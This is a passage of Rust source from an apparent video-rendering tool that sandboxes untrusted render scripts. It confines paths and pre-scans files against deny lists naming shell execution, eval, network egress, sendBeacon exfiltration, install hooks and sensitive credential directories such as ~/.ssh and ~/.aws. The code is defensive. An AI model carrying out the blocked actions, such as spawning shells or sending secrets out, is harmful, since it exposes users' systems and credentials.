            args.push("--out".to_owned());
            args.push(p.to_string_lossy().into_owned());
        }
        if let Some(spec) = spec_rel {
            let p = confine_project_path(project_root, spec)?;
            args.push("--spec".to_owned());
            args.push(p.to_string_lossy().into_owned());
        }
        if let Some(proj) = project_dir_rel {
            let p = confine_project_path(project_root, proj)?;
            args.push("--project".to_owned());
            args.push(p.to_string_lossy().into_owned());
        }
        if let Some(qa_dir) = qa_dir_rel {
            let p = confine_project_path(project_root, qa_dir)?;
            args.push("--qa".to_owned());
            args.push(p.to_string_lossy().into_owned());
        }
        Ok(args)
    }

    /// Runs `scripts/deliver.py` inside the kernel sandbox.
    #[allow(clippy::too_many_arguments)]
    pub fn deliver(
        &self,
        project_root: &Path,
        workdir: &Path,
        mp4_rel: Option<&Path>,
        out_dir_rel: Option<&Path>,
        spec_rel: Option<&Path>,
        project_dir_rel: Option<&Path>,
        qa_dir_rel: Option<&Path>,
        verify_notes_rel: Option<&Path>,
    ) -> Result<HuashuCommandOutput, CodeFilmError> {
        let args = self.build_deliver_args(
            project_root,
            mp4_rel,
            out_dir_rel,
            spec_rel,
            project_dir_rel,
            qa_dir_rel,
            verify_notes_rel,
        )?;
        for target in [spec_rel, project_dir_rel, mp4_rel, verify_notes_rel]
            .into_iter()
            .flatten()
        {
            self.verify_target_assets(project_root, workdir, Some(target))?;
        }
        let mut cmd = self.build_sandboxed_command(workdir, project_root, &args)?;
        run_bounded_output(&mut cmd, DEFAULT_EXECUTION_TIMEOUT, "huashu-art deliver")
    }

    /// Builds argv for `scripts/check_release.py check --repo <dir>`.
    pub fn build_check_release_args(&self, repo_dir: &Path) -> Result<Vec<String>, CodeFilmError> {
        for comp in repo_dir.components() {
            if matches!(comp, Component::ParentDir) {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "path traversal rejected in repo_dir: {}",
                    repo_dir.display()
                )));
            }
        }
        let meta = std::fs::symlink_metadata(repo_dir)?;
        if meta.file_type().is_symlink() || !meta.is_dir() {
            return Err(CodeFilmError::SandboxRejected(format!(
                "check_release repo_dir must be a regular directory: {}",
                repo_dir.display()
            )));
        }
        let canon = std::fs::canonicalize(repo_dir)?;
        Ok(vec![
            self.script_path("check_release.py")
                .to_string_lossy()
                .into_owned(),
            "check".to_owned(),
            "--repo".to_owned(),
            canon.to_string_lossy().into_owned(),
        ])
    }

    /// Runs `scripts/check_release.py check --repo <dir>` inside the kernel sandbox.
    pub fn check_release(&self, repo_dir: &Path) -> Result<HuashuCommandOutput, CodeFilmError> {
        let args = self.build_check_release_args(repo_dir)?;
        let canon = std::fs::canonicalize(repo_dir)?;
        let mut cmd = self.build_sandboxed_command(&canon, &canon, &args)?;
        run_bounded_output(&mut cmd, DEFAULT_QA_TIMEOUT, "huashu-art check_release")
    }

    fn validate_style_or_recipe_id(&self, recipe_id: &str) -> Result<(), CodeFilmError> {
        if HUASHU_ART_RECIPES.iter().any(|r| r.id == recipe_id)
            || FALLBACK_ART_STYLES.iter().any(|&(id, ..)| id == recipe_id)
            || self.list_styles(None).iter().any(|s| s.id == recipe_id)
        {
            return Ok(());
        }
        Err(CodeFilmError::SandboxRejected(format!(
            "unknown huashu art style or recipe id: {recipe_id}"
        )))
    }
}

/// Resolves a managed subpath under Clipnic's data root with per-subpath fallback
/// to legacy `video-hub-pro` so newly installed engines never shadow existing ones.
pub(crate) fn resolve_data_subpath(rel: &str) -> PathBuf {
    let home = std::env::var_os("HOME").map_or_else(|| PathBuf::from("/tmp"), PathBuf::from);
    vh_core::compat::data_subpath(&home, rel)
}

/// Resolves the managed Clipnic data root respecting `CLIPNIC_DATA_DIR`, then `XDG_DATA_HOME`,
/// defaulting to `$HOME/.local/share/clipnic`.
#[allow(dead_code)]
pub(crate) fn resolve_data_dir() -> PathBuf {
    if let Ok(vh_data) = vh_core::compat::var("CLIPNIC_DATA_DIR")
        && !vh_data.trim().is_empty()
    {
        return PathBuf::from(vh_data);
    }
    if let Ok(xdg) = std::env::var("XDG_DATA_HOME")
        && !xdg.trim().is_empty()
    {
        return vh_core::compat::root(Path::new(&xdg));
    }
    let home = std::env::var_os("HOME").map_or_else(|| PathBuf::from("/tmp"), PathBuf::from);
    vh_core::compat::root(&home.join(".local/share"))
}

/// Resolves the `Playwright` browser cache directory (`PLAYWRIGHT_BROWSERS_PATH` or
/// `$HOME/.cache/ms-playwright`).
pub(crate) fn resolve_playwright_browsers_path() -> PathBuf {
    if let Ok(pw) = std::env::var("PLAYWRIGHT_BROWSERS_PATH")
        && !pw.trim().is_empty()
    {
        return PathBuf::from(pw);
    }
    let home = std::env::var_os("HOME").map_or_else(|| PathBuf::from("/tmp"), PathBuf::from);
    home.join(".cache/ms-playwright")
}

pub(crate) fn populated_dir(path: &Path) -> bool {
    path.read_dir()
        .is_ok_and(|mut entries| entries.any(|entry| entry.is_ok()))
}

/// Resolves `bin/python` or `bin/python3` inside a specific Python virtualenv directory.
pub(crate) fn resolve_venv_python(venv_dir: &Path) -> Option<PathBuf> {
    let py = venv_dir.join("bin").join("python");
    if py.is_file() {
        return Some(py);
    }
    let py3 = venv_dir.join("bin").join("python3");
    if py3.is_file() {
        return Some(py3);
    }
    None
}

/// Resolves the managed virtualenv Python binary, failing closed with a clear setup error instead
/// of silently falling back to system `python3`.
pub(crate) fn require_venv_python(
    venv_dir: &Path,
    engine_label: &str,
) -> Result<PathBuf, CodeFilmError> {
    resolve_venv_python(venv_dir).ok_or_else(|| {
        CodeFilmError::SandboxRejected(format!(
            "{engine_label} requires managed Python venv at {} (run studio setup to install the huashu-suite venv; refusing silent system python3 fallback)",
            venv_dir.join("bin").join("python").display()
        ))
    })
}

/// Resolves the shared Node modules directory (`<data_dir>/node/huashu-node-modules`).
pub(crate) fn resolve_node_modules_dir() -> PathBuf {
    resolve_data_subpath("node/huashu-node-modules")
}

/// Resolves the local `node` executable without ever downloading binaries.
pub(crate) fn resolve_node_bin() -> Option<PathBuf> {
    find_in_path("node").or_else(|| {
        for candidate in ["/usr/bin/node", "/usr/local/bin/node"] {
            let path = PathBuf::from(candidate);
            if path.is_file() {
                return Some(path);
            }
        }
        None
    })
}

/// Shared cloud-script refusal guard across all Huashu Best One adapters.
pub(crate) fn validate_cloud_script_guard(
    script_name: &str,
    allow_cloud_opt_in: bool,
) -> Result<(), CodeFilmError> {
    let lower = script_name.trim().replace('\\', "/").to_ascii_lowercase();
    let is_cloud = lower.contains("scripts/cloud/")
        || BLOCKED_CLOUD_SCRIPTS
            .iter()
            .any(|blocked| lower == *blocked || lower.ends_with(&format!("/{blocked}")));
    if is_cloud && !allow_cloud_opt_in {
        return Err(CodeFilmError::SandboxRejected(format!(
            "cloud script '{script_name}' is disabled by default; explicit allow_cloud_opt_in is required"
        )));
    }
    Ok(())
}

pub(crate) fn validate_non_negative_finite_f64(val: f64, label: &str) -> Result<(), CodeFilmError> {
    if !val.is_finite() || val < 0.0 {
        return Err(CodeFilmError::SandboxRejected(format!(
            "{label} must be a finite non-negative number (got {val})"
        )));
    }
    Ok(())
}

pub(crate) fn validate_non_negative_finite_f32(val: f32, label: &str) -> Result<(), CodeFilmError> {
    if !val.is_finite() || val < 0.0 {
        return Err(CodeFilmError::SandboxRejected(format!(
            "{label} must be a finite non-negative number (got {val})"
        )));
    }
    Ok(())
}

pub(crate) fn read_file_bounded_lossy(
    path: &Path,
    max_bytes: usize,
) -> Result<String, CodeFilmError> {
    let file = std::fs::File::open(path)?;
    let mut buf = Vec::new();
    file.take(max_bytes as u64).read_to_end(&mut buf)?;
    Ok(String::from_utf8_lossy(&buf).into_owned())
}

fn read_file_strict_bounded_bytes(path: &Path, max_bytes: usize) -> Result<Vec<u8>, CodeFilmError> {
    let file = std::fs::File::open(path)?;
    if file.metadata()?.len() > max_bytes as u64 {
        return Err(CodeFilmError::SandboxRejected(format!(
            "source file exceeds maximum scan size ({max_bytes} bytes): {}",
            path.display()
        )));
    }
    let mut buf = Vec::new();
    let limit = (max_bytes as u64).saturating_add(1);
    file.take(limit).read_to_end(&mut buf)?;
    if buf.len() > max_bytes {
        return Err(CodeFilmError::SandboxRejected(format!(
            "source file exceeds maximum scan size ({max_bytes} bytes): {}",
            path.display()
        )));
    }
    Ok(buf)
}

pub(crate) fn read_file_strict_bounded_lossy(
    path: &Path,
    max_bytes: usize,
) -> Result<String, CodeFilmError> {
    let bytes = read_file_strict_bounded_bytes(path, max_bytes)?;
    Ok(String::from_utf8_lossy(&bytes).into_owned())
}

fn scan_huashu_source_content(path: &Path) -> Result<(), CodeFilmError> {
    let ext = path
        .extension()
        .and_then(std::ffi::OsStr::to_str)
        .unwrap_or("")
        .to_ascii_lowercase();
    if !matches!(
        ext.as_str(),
        "html" | "htm" | "js" | "mjs" | "cjs" | "json" | "css"
    ) {
        return Ok(());
    }
    let content = read_file_strict_bounded_lossy(path, MAX_ASSET_CONTENT_SCAN_BYTES)?;
    let lower = content.replace('\\', "/").to_ascii_lowercase();
    for marker in BLOCKED_SOURCE_CONTENT_MARKERS {
        if lower.contains(marker) {
            return Err(CodeFilmError::SandboxRejected(format!(
                "forbidden non-MIT asset reference '{marker}' blocked in {}",
                path.display()
            )));
        }
    }
    Ok(())
}

fn is_numbered_style_id(stem: &str) -> bool {
    let bytes = stem.as_bytes();
    bytes.len() > 3
        && bytes[0].is_ascii_digit()
        && bytes[1].is_ascii_digit()
        && bytes[2] == b'_'
}

fn extract_markdown_heading(path: &Path) -> Option<String> {
    let raw = std::fs::read_to_string(path).ok()?;
    for line in raw.lines().take(10) {
        let trimmed = line.trim();
        if let Some(title) = trimmed.strip_prefix("# ") {
            let clean = title.trim();
            if !clean.is_empty() {
                return Some(clean.to_owned());
            }
        }
    }
    None
}

fn title_from_style_id(stem: &str) -> String {
    stem.split('_')
        .skip(1)
        .filter(|part| !part.is_empty())
        .map(|part| {
            let mut chars = part.chars();
            match chars.next() {
                None => String::new(),
                Some(first) => format!("{}{}", first.to_ascii_uppercase(), chars.as_str()),
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

fn validate_csv_timestamps(csv: &str) -> Result<String, CodeFilmError> {
    let trimmed = csv.trim();
    if trimmed.is_empty() {
        return Err(CodeFilmError::SandboxRejected(
            "stills timestamp CSV must not be empty".to_owned(),
        ));
    }
    let mut parts = Vec::new();
    for raw in trimmed.split(',') {
        let item = raw.trim();
        let val: f64 = item.parse().map_err(|_| {
            CodeFilmError::SandboxRejected(format!(
                "invalid timestamp in stills CSV: '{item}'"
            ))
        })?;
        if !val.is_finite() || val < 0.0 {
            return Err(CodeFilmError::SandboxRejected(format!(
                "stills timestamp must be a finite non-negative number: '{item}'"
            )));
        }
        parts.push(item.to_owned());
    }
    Ok(parts.join(","))
}

pub(crate) fn validate_safe_token(value: &str, label: &str) -> Result<(), CodeFilmError> {
    let trimmed = value.trim();
    if trimmed.is_empty()
        || trimmed != value
        || trimmed.starts_with('-')
        || trimmed.starts_with('.')
        || trimmed.contains("..")
        || !trimmed
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.'))
    {
        return Err(CodeFilmError::SandboxRejected(format!(
            "invalid {label} identifier: '{value}'"
        )));
    }
    Ok(())
}

struct TargetScanScope {
    canon_project_root: PathBuf,
    scan_dir: PathBuf,
    target_file: Option<PathBuf>,
    is_project_root: bool,
}

fn resolve_target_scope(
    project_root: &Path,
    workdir: &Path,
    target_rel: Option<&Path>,
) -> Result<TargetScanScope, CodeFilmError> {
    let root_meta = std::fs::symlink_metadata(project_root)?;
    if root_meta.file_type().is_symlink() || !root_meta.is_dir() {
        return Err(CodeFilmError::SandboxRejected(format!(
            "project_root must be a regular directory: {}",
            project_root.display()
        )));
    }
    let work_meta = std::fs::symlink_metadata(workdir)?;
    if work_meta.file_type().is_symlink() || !work_meta.is_dir() {
        return Err(CodeFilmError::SandboxRejected(format!(
            "huashu workdir must be a regular directory: {}",
            workdir.display()
        )));
    }
    let canon_project_root = std::fs::canonicalize(project_root)?;
    let canon_workdir = std::fs::canonicalize(workdir)?;
    if !canon_workdir.starts_with(&canon_project_root) {
        return Err(CodeFilmError::SandboxRejected(format!(
            "huashu workdir {} escapes project_root {}",
            workdir.display(),
            project_root.display()
        )));
    }

    let (scan_dir, target_file) = if let Some(rel) = target_rel {
        let confined = confine_project_path(project_root, rel)?;
        if confined.is_dir() {
            (confined, None)
        } else {
            let file_opt = confined.is_file().then_some(confined.clone());
            let dir = confined
                .parent()
                .filter(|p| p.is_dir() && p.starts_with(&canon_project_root))
                .map_or_else(|| canon_workdir.clone(), Path::to_path_buf);
            (dir, file_opt)
        }
    } else {
        (canon_workdir, None)
    };

    let is_project_root = scan_dir == canon_project_root;
    Ok(TargetScanScope {
        canon_project_root,
        scan_dir,
        target_file,
        is_project_root,
    })
}

fn verify_dir_camel_clean(dir: &Path) -> Result<(), CodeFilmError> {
    let report = scan_untrusted_source_tree(dir)?;
    if !report.clean {
        let preview = report.findings.first().map_or_else(
            || "security finding detected".to_owned(),
            |f| format!("{} ({}): {}", f.file, f.pattern, f.reason),
        );
        return Err(CodeFilmError::SandboxRejected(format!(
            "untrusted workdir failed CaMeL pre-scan ({} findings): {preview}",
            report.findings.len()
        )));
    }
    Ok(())
}

fn verify_workdir_clean(
    project_root: &Path,
    workdir: &Path,
    target_rel: Option<&Path>,
) -> Result<(), CodeFilmError> {
    let scope = resolve_target_scope(project_root, workdir, target_rel)?;
    if scope.is_project_root {
        for entry in std::fs::read_dir(&scope.scan_dir)? {
            let entry = entry?;
            let entry_path = entry.path();
            let meta = std::fs::symlink_metadata(&entry_path)?;
            if meta.file_type().is_symlink() {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "untrusted workdir failed CaMeL pre-scan (1 findings): {} (symlink): symlinks are refused inside render sandboxes",
                    entry.file_name().to_string_lossy()
                )));
            }
            if meta.is_dir() {
                if let Some(name) = entry.file_name().to_str()
                    && (matches!(name, "node_modules" | "target" | ".git" | "out" | "dist")
                        || UNRELATED_PROJECT_ROOT_DIRS.contains(&name))
                {
                    continue;
                }
                verify_dir_camel_clean(&entry_path)?;
            } else if meta.is_file() {
                scan_single_file_camel(&entry_path, &scope.scan_dir)?;
            }
        }
    } else {
        verify_dir_camel_clean(&scope.scan_dir)?;
    }

    if let Some(spec_path) = scope.target_file.as_deref() {
        for dep in extract_declared_spec_dependencies(spec_path, &scope.canon_project_root)? {
            let meta = match std::fs::symlink_metadata(&dep) {
                Ok(meta) => meta,
                Err(err) if err.kind() == std::io::ErrorKind::NotFound => continue,
                Err(err) => return Err(CodeFilmError::Io(err)),
            };
            if meta.file_type().is_symlink() {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "symlink rejected in declared spec dependency: {}",
                    dep.display()
                )));
            }
            if meta.is_file() {
                scan_single_file_camel(&dep, &scope.canon_project_root)?;
            } else if meta.is_dir() {
                verify_dep_dir_camel_rec(&dep, &scope.canon_project_root, 0)?;
            }
        }
    }
    Ok(())
}

fn verify_dep_dir_camel_rec(
    dir: &Path,
    canon_project_root: &Path,
    depth: usize,
) -> Result<(), CodeFilmError> {
    if depth > MAX_DEP_SCAN_DEPTH {
        return Err(CodeFilmError::SandboxRejected(format!(
            "declared spec dependency directory exceeds maximum CaMeL scan depth ({MAX_DEP_SCAN_DEPTH}): {}",
            dir.display()
        )));
    }
    for entry in std::fs::read_dir(dir)? {
        let entry = entry?;
        let entry_path = entry.path();
        let meta = std::fs::symlink_metadata(&entry_path)?;
        if meta.file_type().is_symlink() {
            return Err(CodeFilmError::SandboxRejected(format!(
                "symlink rejected inside declared spec dependency directory: {}",
                entry_path.display()
            )));
        }
        if meta.is_dir() {
            verify_dep_dir_camel_rec(&entry_path, canon_project_root, depth + 1)?;
        } else if meta.is_file() {
            scan_single_file_camel(&entry_path, canon_project_root)?;
        }
    }
    Ok(())
}

fn scan_single_file_camel(path: &Path, root: &Path) -> Result<(), CodeFilmError> {
    let name = path
        .file_name()
        .and_then(std::ffi::OsStr::to_str)
        .unwrap_or("");
    let ext = path
        .extension()
        .and_then(std::ffi::OsStr::to_str)
        .unwrap_or("")
        .to_ascii_lowercase();
    let lang_rules: &[(&str, &str)] = if name.eq_ignore_ascii_case("package.json") {
        &[
            ("preinstall", "npm preinstall lifecycle hook forbidden inside untrusted sandbox"),
            ("postinstall", "npm postinstall lifecycle hook forbidden inside untrusted sandbox"),
            ("prepare", "npm prepare lifecycle hook forbidden inside untrusted sandbox"),
        ]
    } else {
        match ext.as_str() {
            "ts" | "tsx" | "js" | "jsx" | "mjs" | "cjs" => &[
                ("child_process", "shell command execution forbidden inside untrusted video components"),
                ("node:child_process", "shell command execution forbidden inside untrusted video components"),
                ("eval(", "dynamic eval forbidden inside untrusted video components"),
                ("new Function", "dynamic Function constructor forbidden inside untrusted video components"),
                ("process.env", "direct environment access forbidden inside render components"),
                ("fetch(", "network fetch forbidden inside offline render components"),
                ("XMLHttpRequest", "XMLHttpRequest network egress forbidden inside offline render components"),
                ("WebSocket", "WebSocket network egress forbidden inside offline render components"),
                ("navigator.sendBeacon", "sendBeacon exfiltration forbidden inside offline render components"),
                ("node:net", "raw socket networking forbidden inside untrusted video components"),
                ("node:http", "raw HTTP networking forbidden inside untrusted video components"),
                ("node:https", "raw HTTPS networking forbidden inside untrusted video components"),
                ("node:dgram", "UDP datagram networking forbidden inside untrusted video components"),
            ],
            "rs" => &[
                ("std::process::Command", "process execution forbidden inside untrusted fframes composition"),
                ("include_bytes!(\"/etc", "host system file inclusion forbidden"),
                ("include_str!(\"/etc", "host system file inclusion forbidden"),
                ("std::net::", "network socket access forbidden inside untrusted fframes composition"),
                ("std::os::unix::net", "Unix domain socket access forbidden inside untrusted fframes composition"),
                ("UnixStream", "Unix domain socket stream forbidden inside untrusted fframes composition"),
                ("TcpStream", "TCP socket stream forbidden inside untrusted fframes composition"),
                ("reqwest", "HTTP client access forbidden inside untrusted fframes composition"),
            ],
            "py" => &[
                ("socket", "socket access forbidden inside untrusted Python render script"),
                ("subprocess", "subprocess execution forbidden inside untrusted Python render script"),
                ("os.system", "shell execution forbidden inside untrusted Python render script"),
                ("os.popen", "shell pipe execution forbidden inside untrusted Python render script"),
                ("urllib", "urllib network access forbidden inside untrusted Python render script"),
                ("requests", "requests HTTP client forbidden inside untrusted Python render script"),
                ("http.client", "http.client network access forbidden inside untrusted Python render script"),
                ("httpx", "httpx HTTP client forbidden inside untrusted Python render script"),
                ("aiohttp", "aiohttp HTTP client forbidden inside untrusted Python render script"),
                ("eval(", "dynamic eval forbidden inside untrusted Python render script"),
                ("exec(", "dynamic exec forbidden inside untrusted Python render script"),
                ("__import__", "dynamic import forbidden inside untrusted Python render script"),
                ("ctypes", "native FFI ctypes forbidden inside untrusted Python render script"),
            ],
            "html" | "htm" => &[
                ("fetch(", "network fetch forbidden inside untrusted HTML code-film"),
                ("XMLHttpRequest", "XMLHttpRequest network egress forbidden inside untrusted HTML code-film"),
                ("WebSocket", "WebSocket network egress forbidden inside untrusted HTML code-film"),
                ("navigator.sendBeacon", "sendBeacon exfiltration forbidden inside untrusted HTML code-film"),
                ("EventSource", "EventSource network stream forbidden inside untrusted HTML code-film"),
                ("eval(", "dynamic eval forbidden inside untrusted HTML code-film"),
                ("new Function", "dynamic Function constructor forbidden inside untrusted HTML code-film"),
                ("window.open(", "window.open navigation forbidden inside untrusted HTML code-film"),
                ("<iframe", "embedded iframe forbidden inside untrusted HTML code-film"),
            ],
            "hs" => &[
                ("System.Process", "process execution forbidden inside untrusted Haskell animation"),
                ("Network.Socket", "socket networking forbidden inside untrusted Haskell animation"),
                ("Network.HTTP", "HTTP networking forbidden inside untrusted Haskell animation"),
                ("unsafePerformIO", "unsafePerformIO side effects forbidden inside untrusted Haskell animation"),
                ("foreign import", "FFI foreign import forbidden inside untrusted Haskell animation"),
                ("System.Environment", "environment inspection forbidden inside untrusted Haskell animation"),
                ("socket", "socket access forbidden inside untrusted Haskell animation"),
            ],
            "cabal" => &[
                ("custom-setup", "custom-setup build hooks forbidden inside untrusted cabal manifest"),
                ("build-type: Custom", "Custom build-type hooks forbidden inside untrusted cabal manifest"),
                ("network", "network package dependency forbidden inside untrusted cabal manifest"),
                ("http-client", "http-client dependency forbidden inside untrusted cabal manifest"),
                ("http-conduit", "http-conduit dependency forbidden inside untrusted cabal manifest"),
                ("process", "process package dependency forbidden inside untrusted cabal manifest"),
            ],
            _ => return Ok(()),
        }
    };

    let rel = path
        .strip_prefix(root)
        .unwrap_or(path)
        .to_string_lossy()
        .replace('\\', "/");
    let bytes = std::fs::read(path)?;
    let Ok(content) = std::str::from_utf8(&bytes) else {
        return Err(CodeFilmError::SandboxRejected(format!(
            "untrusted workdir failed CaMeL pre-scan (1 findings): {rel} (non-utf8): non-UTF-8 or obfuscated binary bytes forbidden inside untrusted source file"
        )));
    };
    let content_lower = content.to_ascii_lowercase();
    let is_html = matches!(ext.as_str(), "html" | "htm");
    for &(pat, reason) in lang_rules {
        let matched = if is_html {
            content_lower.contains(&pat.to_ascii_lowercase())
        } else {
            content.contains(pat)
        };
        if matched {
            return Err(CodeFilmError::SandboxRejected(format!(
                "untrusted workdir failed CaMeL pre-scan (1 findings): {rel} ({pat}): {reason}"
            )));
        }
    }
    if let Some((pat, reason)) = crate::sandbox::sensitive_source_markers(&content_lower).next() {
        return Err(CodeFilmError::SandboxRejected(format!(
            "untrusted workdir failed CaMeL pre-scan (1 findings): {rel} ({pat}): {reason}"
        )));
    }
    if let Some(marker) = vh_core::ipc::socket_marker(content) {
        return Err(CodeFilmError::SandboxRejected(format!(
            "untrusted workdir failed CaMeL pre-scan (1 findings): {rel} ({marker}): reference to host Clipnic IPC socket forbidden"
        )));
    }
    let url_buf = content
        .replace("xmlns=\"http://www.w3.org/2000/svg\"", "xmlns=\"svg\"")
        .replace("xmlns='http://www.w3.org/2000/svg'", "xmlns='svg'")
        .replace("xmlns:xlink=\"http://www.w3.org/1999/xlink\"", "xmlns:xlink=\"xlink\"")
        .replace("xmlns:xlink='http://www.w3.org/1999/xlink'", "xmlns:xlink='xlink'")
        .to_ascii_lowercase();
    for &(pat, reason) in &[
        ("http://", "outbound HTTP URL forbidden inside offline render sandbox"),
        ("https://", "outbound HTTPS URL forbidden inside offline render sandbox"),
    ] {
        if url_buf.contains(pat) {
            return Err(CodeFilmError::SandboxRejected(format!(
                "untrusted workdir failed CaMeL pre-scan (1 findings): {rel} ({pat}): {reason}"
            )));
        }
    }
    Ok(())
}

fn extract_declared_spec_dependencies(
    spec_path: &Path,
    canon_project_root: &Path,
) -> Result<Vec<PathBuf>, CodeFilmError> {
    if !spec_path
        .extension()
        .and_then(std::ffi::OsStr::to_str)
        .is_some_and(|e| e.eq_ignore_ascii_case("json"))
    {
        return Ok(Vec::new());
    }
    let bytes = read_file_strict_bounded_bytes(spec_path, MAX_ASSET_CONTENT_SCAN_BYTES)?;
    let raw = std::str::from_utf8(&bytes).map_err(|err| {
        CodeFilmError::SandboxRejected(format!(
            "non-UTF-8 JSON spec file rejected {}: {err}",
            spec_path.display()
        ))
    })?;
    let json = serde_json::from_str::<serde_json::Value>(raw).map_err(|err| {
        CodeFilmError::SandboxRejected(format!(
            "malformed JSON spec file rejected {}: {err}",
            spec_path.display()
        ))
    })?;
    let spec_dir = spec_path.parent().unwrap_or(canon_project_root);
    let mut raw_refs = Vec::new();
    collect_spec_asset_strings(&json, false, 0, &mut raw_refs)?;

    let mut deps = Vec::new();
    for candidate in raw_refs {
        let trimmed = candidate.trim();
        if trimmed.is_empty() {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if has_url_scheme(&lower) {
            return Err(CodeFilmError::UrlBlocked(trimmed.to_owned()));
        }
        let candidate_path = Path::new(trimmed);
        let local_exists = !candidate_path.is_absolute()
            && std::fs::symlink_metadata(spec_dir.join(candidate_path)).is_ok();
        if !looks_like_file_path_ref(trimmed) && !local_exists {
            continue;
        }
        let joined = if candidate_path.is_absolute() {
            confine_project_path(canon_project_root, candidate_path)?
        } else {
            let norm = normalize_lexical_path(&spec_dir.join(candidate_path));
            if !norm.starts_with(canon_project_root) {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "spec asset reference '{trimmed}' escapes project_root {}",
                    canon_project_root.display()
                )));
            }
            norm
        };
        if !deps.contains(&joined) {
            deps.push(joined);
        }
    }
    Ok(deps)
}

fn looks_like_file_path_ref(trimmed: &str) -> bool {
    if trimmed.contains('/') || trimmed.contains('\\') || trimmed.contains("..") {
        return true;
    }
    Path::new(trimmed)
        .extension()
        .and_then(std::ffi::OsStr::to_str)
        .is_some_and(|ext| {
            (2..=6).contains(&ext.len()) && ext.bytes().all(|b| b.is_ascii_alphanumeric())
        })
}

fn collect_spec_asset_strings(
    value: &serde_json::Value,
    in_asset_container: bool,
    depth: usize,
    out: &mut Vec<String>,
) -> Result<(), CodeFilmError> {
    if depth > MAX_SPEC_JSON_DEPTH {
        return Err(CodeFilmError::SandboxRejected(format!(
            "JSON spec nesting exceeds maximum inspection depth ({MAX_SPEC_JSON_DEPTH})"
        )));
    }
    match value {
        serde_json::Value::Object(map) => {
            for (k, v) in map {
                let key_lower = k.to_ascii_lowercase();
                let is_asset_key = matches!(
                    key_lower.as_str(),
                    "frames"
                        | "image"
                        | "images"
                        | "src"
                        | "font"
                        | "fonts"
                        | "audio"
                        | "video"
                        | "background"
                        | "logo"
                        | "script"
                        | "scripts"
                        | "file"
                        | "path"
                        | "asset"
                        | "assets"
                        | "texture"
                        | "sprite"
                        | "poster"
                        | "thumbnail"
                        | "html"
                        | "css"
                        | "href"
                        | "url"
                );
                let child_in_container = in_asset_container || is_asset_key;
                if child_in_container && let Some(s) = v.as_str() {
                    out.push(s.to_owned());
                } else {
                    collect_spec_asset_strings(v, child_in_container, depth + 1, out)?;
                }
            }
        }
        serde_json::Value::Array(items) => {
            for item in items {
                collect_spec_asset_strings(item, in_asset_container, depth + 1, out)?;
            }
        }
        serde_json::Value::String(s) if in_asset_container => {
            out.push(s.clone());
        }
        _ => {}
    }
    Ok(())
}

pub(crate) fn normalize_lexical_path(path: &Path) -> PathBuf {
    let mut out = PathBuf::new();
    for comp in path.components() {
        match comp {
            Component::Prefix(p) => out.push(p.as_os_str()),
            Component::RootDir => out.push(comp.as_os_str()),
            Component::CurDir => {}
            Component::ParentDir => {
                if !matches!(
                    out.components().next_back(),
                    None | Some(Component::RootDir | Component::Prefix(_))
                ) {
                    out.pop();
                }
            }
            Component::Normal(seg) => out.push(seg),
        }
    }
    out
}

fn is_system_ro_covered(path: &Path) -> bool {
    ["/usr", "/bin", "/sbin", "/lib", "/lib64"]
        .iter()
        .any(|prefix| path.starts_with(prefix))
}

/// Returns `true` when `path` is a broad user or OS root directory (such as `$HOME`, `~/.local`,
/// `~/.local/share`, `/`, `/home`, `/var/home`, `/etc`, `/root`, or sensitive user dotdirs like
/// `~/.ssh`, `~/.gnupg`, `~/.aws`, `~/.kube`, `~/.config`, `~/.claude`, `~/.codex`, `~/.gemini`)
/// that must never be bind-mounted wholesale into a render sandbox.
pub(crate) fn is_broad_sensitive_root(path: &Path) -> bool {
    let mut candidates = vec![normalize_lexical_path(path)];
    if let Ok(canon) = std::fs::canonicalize(path) {
        let canon_norm = normalize_lexical_path(&canon);
        if !candidates.contains(&canon_norm) {
            candidates.push(canon_norm);
        }
    }

    let mut sensitive_system_prefixes = vec![
        PathBuf::from("/etc"),
        PathBuf::from("/root"),
        PathBuf::from("/var/roothome"),
    ];
    for sys in ["/etc", "/root"] {
        if let Ok(canon) = std::fs::canonicalize(sys) {
            let canon_norm = normalize_lexical_path(&canon);
            if !sensitive_system_prefixes.contains(&canon_norm) {
                sensitive_system_prefixes.push(canon_norm);
            }
        }
    }

    let mut home_bases = Vec::new();
    if let Ok(home) = std::env::var("HOME")
        && !home.trim().is_empty()
    {
        let lex = normalize_lexical_path(Path::new(&home));
        home_bases.push(lex.clone());
        if let Ok(canon_home) = std::fs::canonicalize(&home) {
            let canon_norm = normalize_lexical_path(&canon_home);
            if !home_bases.contains(&canon_norm) {
                home_bases.push(canon_norm);
            }
        }
        if let Ok(rest) = lex.strip_prefix("/var/home") {
            let alias = Path::new("/home").join(rest);
            if !home_bases.contains(&alias) {
                home_bases.push(alias);
            }
        } else if let Ok(rest) = lex.strip_prefix("/home") {
            let alias = Path::new("/var/home").join(rest);
            if !home_bases.contains(&alias) {
                home_bases.push(alias);
            }
        }
    }

    let mut sensitive_home_prefixes = Vec::new();
    for base in &home_bases {
        for dotdir in SENSITIVE_HOME_DOTDIRS {
            let p = base.join(dotdir);
            if !sensitive_home_prefixes.contains(&p) {
                sensitive_home_prefixes.push(p.clone());
            }
            if let Ok(canon) = std::fs::canonicalize(&p) {
                let canon_norm = normalize_lexical_path(&canon);
                if !sensitive_home_prefixes.contains(&canon_norm) {
                    sensitive_home_prefixes.push(canon_norm);
                }
            }
        }
    }

    for norm in &candidates {
        if matches!(
            norm.to_str(),
            Some(
                "/"
                    | "/usr"
                    | "/bin"
                    | "/sbin"
                    | "/lib"
                    | "/lib64"
                    | "/var"
                    | "/home"
                    | "/var/home"
                    | "/opt"
                    | "/tmp"
                    | "/var/tmp"
            )
        ) {
            return true;
        }
        if sensitive_system_prefixes
            .iter()
            .any(|prefix| norm.starts_with(prefix))
        {
            return true;
        }
        if norm.file_name().and_then(std::ffi::OsStr::to_str) == Some(".local")
            || norm.ends_with(Path::new(".local/share"))
        {
            return true;
        }
        for base in &home_bases {
            if norm == base
                || *norm == base.join(".local")
                || *norm == base.join(".local/share")
                || *norm == base.join(".cache")
            {
                return true;
            }
        }
        if sensitive_home_prefixes
            .iter()
            .any(|prefix| norm.starts_with(prefix))
        {
            return true;
        }
    }
    false
}

